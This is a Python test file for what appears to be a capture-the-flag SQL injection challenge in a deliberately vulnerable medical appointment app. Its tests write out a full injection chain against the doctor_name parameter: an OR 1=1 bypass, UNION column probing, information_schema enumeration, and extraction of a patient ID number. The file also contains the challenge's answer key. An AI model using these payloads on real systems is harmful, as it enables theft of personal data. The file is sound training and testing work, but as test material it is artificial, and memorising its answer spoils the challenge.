"""Q04 — Historical Appointment SQL Injection 测试。

验证：
- 历史预约页面初始状态不执行查询、不泄露任何记录
- 只保留 doctor_name 一个查询条件；正常查询仅返回当前患者自己的记录
- 页面只显示 医生 / 就诊日期 / 状态 三列，不泄露 id_card / account_no / staff_no
- doctor_name 为唯一漏洞参数（真实 SQLi）；`x' OR 1=1#` 会绕过患者归属但
  不能直接泄露目标数据（隐藏列）
- 玩家可通过 UNION 判断列数（7 列，可见第 4/6/7 列）、经
  information_schema 发现表名/字段名，最终提取目标 id_card
- q04 连接最小权限只读，无法读主库与框架表；Resolver 动态取答案
"""

from conftest import login

ANSWER = '154216'


def test_history_requires_patient_role(client):
    assert client.get('/patient/history', follow_redirects=False).status_code == 302
    login(client, 'doctor1', 'doctor123')
    assert client.get('/patient/history').status_code == 403
    client.get('/logout')
    login(client, 'test', 'test12345')
    assert client.get('/patient/history').status_code == 200


def test_history_initial_page_empty_and_single_filter(client):
    """初始页面不执行查询、不显示任何记录；只保留医生姓名一个查询条件。"""
    login(client, 'test', 'test12345')
    text = client.get('/patient/history').get_data(as_text=True)
    assert '请输入医生姓名查询历史预约' in text
    assert '赵磊' not in text
    assert '王强' not in text
    # 不再有日期/状态查询条件
    assert 'name="visit_date"' not in text
    assert 'name="status"' not in text


def test_history_normal_query_scoped_to_current_patient(client):
    """正常查询只返回当前患者自己的记录（test 在归档域中无记录 → 空结果）。"""
    login(client, 'test', 'test12345')
    text = client.get('/patient/history',
                      query_string={'doctor_name': '王强'}).get_data(as_text=True)
    assert '赵磊' not in text
    assert '<td>王强</td>' not in text
    assert '暂无符合条件的记录' in text


def test_history_page_no_sensitive_columns(client):
    """正常页面不泄露 id_card / account_no / 工号等敏感字段。"""
    login(client, 'test', 'test12345')
    for params in ({'doctor_name': '王强'}, {'doctor_name': '张伟'}, {}):
        text = client.get('/patient/history',
                          query_string=params).get_data(as_text=True)
        assert '154216' not in text, params
        assert '110101' not in text, params
        assert 'ACC-' not in text, params
        assert '身份证' not in text, params
        assert '内部账号' not in text, params
        assert '工号' not in text, params


def test_q04_sqli_or_true_does_not_leak_target_data(client):
    """`x' OR 1=1#` 绕过患者归属返回全部行，但只显示医生/日期/状态三列，
    不会直接泄露 id_card 等 Q04 目标数据。"""
    login(client, 'test', 'test12345')
    payload = "x' OR 1=1#"
    text = client.get('/patient/history',
                      query_string={'doctor_name': payload}).get_data(as_text=True)
    for name in ('王强', '张伟', '蒋文静', '韩雪', '孙立群', '冯建军', '郑晓燕', '沈国栋'):
        assert name in text, name
    assert '154216' not in text
    assert 'ACC-' not in text
    assert '110101' not in text


def test_q04_sqli_union_column_discovery(client):
    """UNION 判断列数与可见列位置：共 7 列，页面渲染第 4/6/7 列。

    注意断言使用 <td> 单元格（查询值会回显在表单 input 中，不能直接用全文匹配）。
    """
    login(client, 'test', 'test12345')
    payload = "x' UNION SELECT 'a1','b2','c3','d4','e5','f6','g7'#"
    text = client.get('/patient/history',
                      query_string={'doctor_name': payload}).get_data(as_text=True)
    assert '<td>d4</td>' in text
    assert '<td>f6</td>' in text
    assert '<td>g7</td>' in text
    assert '<td>a1</td>' not in text
    assert '<td>b2</td>' not in text


def test_q04_sqli_table_discovery_via_information_schema(client):
    """通过 information_schema 发现 challenge_q04 域内的表名。"""
    login(client, 'test', 'test12345')
    payload = ("x' UNION SELECT 'a1','b2','c3', table_name, 'e5','f6','g7' "
               "FROM information_schema.tables WHERE table_schema='challenge_q04'#")
    text = client.get('/patient/history',
                      query_string={'doctor_name': payload}).get_data(as_text=True)
    assert '<td>search_records</td>' in text


def test_q04_sqli_column_discovery(client):
    """发现 search_records 表的字段名。"""
    login(client, 'test', 'test12345')
    payload = ("x' UNION SELECT 'a1','b2','c3', column_name, 'e5','f6','g7' "
               "FROM information_schema.columns WHERE table_name='search_records'#")
    text = client.get('/patient/history',
                      query_string={'doctor_name': payload}).get_data(as_text=True)
    assert '<td>id_card</td>' in text
    assert '<td>patient_name</td>' in text


def test_q04_sqli_union_extracts_id_card(client):
    """完整利用链：UNION 将 id_card 映射到可见列，提取目标患者身份证。"""
    login(client, 'test', 'test12345')
    payload = ("x' UNION SELECT 'a1','b2','c3', id_card, 'e5','f6','g7' "
               "FROM search_records WHERE patient_name='赵磊'#")
    text = client.get('/patient/history',
                      query_string={'doctor_name': payload}).get_data(as_text=True)
    assert '<td>110101199203154216</td>' in text
    assert '154216' in text


def test_q04_sqli_cannot_read_main_db(client):
    """UNION 读取主库 users → 权限拒绝 → 页面提示查询失败，无数据泄露。"""
    login(client, 'test', 'test12345')
    payload = ("x' UNION SELECT username, password_hash, 'x', 'x', 'x', '2026-01-01', "
               "'x' FROM medsecure.users#")
    resp = client.get('/patient/history', query_string={'doctor_name': payload})
    text = resp.get_data(as_text=True)
    assert '查询失败' in text
    assert 'pbkdf2' not in text
    assert '系统管理员' not in text


def test_q04_db_user_isolation_direct(app):
    """q04 连接直接读主库 → Access denied。"""
    import pymysql
    with app.app_context():
        from app.db_q04 import get_q04_db
        cur = get_q04_db().cursor()
        try:
            cur.execute('SELECT username FROM medsecure.users LIMIT 1')
            rows = cur.fetchall()
            assert not rows, 'Q04 用户不应能读取 medsecure.users'
        except pymysql.err.OperationalError as exc:
            assert exc.args[0] in (1044, 1142, 1143), exc
        finally:
            cur.close()


def test_resolver_dynamic(app):
    from app.challenges.models import get_challenge
    from app.challenges.services import verify_answer
    with app.app_context():
        c = get_challenge(4)
        assert verify_answer(c, ANSWER) is True
        assert verify_answer(c, '999999') is False


def test_q04_solve_flow(client):
    login(client, 'test', 'test12345')
    resp = client.post('/admin/4/submit', data={'answer': 'wrong'},
                       follow_redirects=True)
    assert '答案不正确' in resp.get_data(as_text=True)
    resp = client.post('/admin/4/submit', data={'answer': ANSWER},
                       follow_redirects=True)
    text = resp.get_data(as_text=True)
    assert '挑战完成' in text
    assert 'MS{' in text


def test_challenge_page_no_leak(client):
    login(client, 'test', 'test12345')
    for path in ('/admin', '/admin/4'):
        text = client.get(path).get_data(as_text=True)
        assert ANSWER not in text
        assert 'SQL Injection' not in text


def test_main_search_still_safe(client):
    """首页综合搜索框保持参数化，不受 Q04 影响。"""
    resp = client.get('/search', query_string={'q': "' OR '1'='1"})
    assert resp.status_code == 200
    assert '查询失败' not in resp.get_data(as_text=True)
